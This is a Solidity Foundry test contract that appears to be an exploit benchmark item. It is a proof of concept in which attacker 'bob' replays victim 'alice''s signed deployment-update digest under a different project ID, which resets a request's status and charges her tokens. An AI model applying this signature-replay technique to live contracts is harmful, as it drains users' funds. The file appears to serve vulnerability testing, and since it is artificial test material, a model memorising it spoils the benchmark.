// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "forge-std/Test.sol";

contract Exploit_112_L03_r1 is ExhibitHarness {
    address internal alice;
    address internal bob;
    address internal worker;
    bytes32 internal projA;
    bytes32 internal projB;
    bytes32 internal reqA;
    bytes internal sig;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);
        worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();
        _attack();
    }

    function _setup() private {
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);

        projA = bytes32("projA");
        vm.prank(alice);
        reqA = blueprint.createAgentWithToken(
            projA, "proposal", address(0), "server", address(mockToken)
        );

        vm.prank(worker);
        blueprint.submitDeploymentRequest(projA, reqA);

        vm.prank(worker);
        blueprint.submitProofOfDeployment(projA, reqA, "proof");

        vm.prank(alice);
        projB = blueprint.createProjectID();

        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projA, "updatedConfig", "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _attack() private {
        uint256 beforeBal = mockToken.balanceOf(alice);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projB, reqA, "updatedConfig", sig
        );

        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", reqA)
        );
        require(ok, "status read failed");
        (uint8 st, ) = abi.decode(ret, (uint8, address));
        assertEq(st, 2, "status not reset to Pickup");

        assertEq(mockToken.balanceOf(alice), beforeBal - 10e18, "victim not charged");
    }
}
